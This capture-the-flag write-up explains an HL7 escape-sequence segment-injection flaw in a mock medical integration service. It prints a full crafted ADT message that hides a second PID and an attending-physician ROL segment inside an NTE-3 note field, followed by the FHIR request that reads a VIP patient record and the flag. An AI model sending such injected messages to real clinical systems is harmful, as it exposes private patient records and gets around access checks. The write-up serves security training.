
# Writeup
**Vuln**: the inbound guard inspects the raw message (PID-3 = allowed patient), but the context parser decodes HL7 escape sequences (`\X0D\` = CR) in free-text fields (NTE-3) *before* splitting segments. Injecting CR + new segments through NTE-3 smuggles a second `PID` (vip-001) and a `ROL` (ATTENDING) into the parsed context while the guard sees only a benign PID.

**Message** (segments separated by CR, MLLP framed 0x0B…0x1C 0x0D):
```
MSH|^~\&|APP|FAC|MB|SE|20261212010000||ADT^A01|C4|P|2.5
EVN|A01|20261212010000
PID|1||pat-100^^^HOSP^MR||Carter^John
NTE|1||x\X0D\PID|1||vip-001^^^HOSP^MR\X0D\ROL|1|AD|ATTENDING^Attending Physician
```
ACK: `MSA|AA|C4|Message accepted; session=<token>`. Then `GET /fhir/Patient/vip-001` with `X-MedBridge-Session: <token>` returns the record; flag in the note.

**Flag**: `LISATHON{hl7_3sc4p3_s3gm3nt_1nj3ct10n}`  (reproduce: `./verify.sh`, `solve.py`)
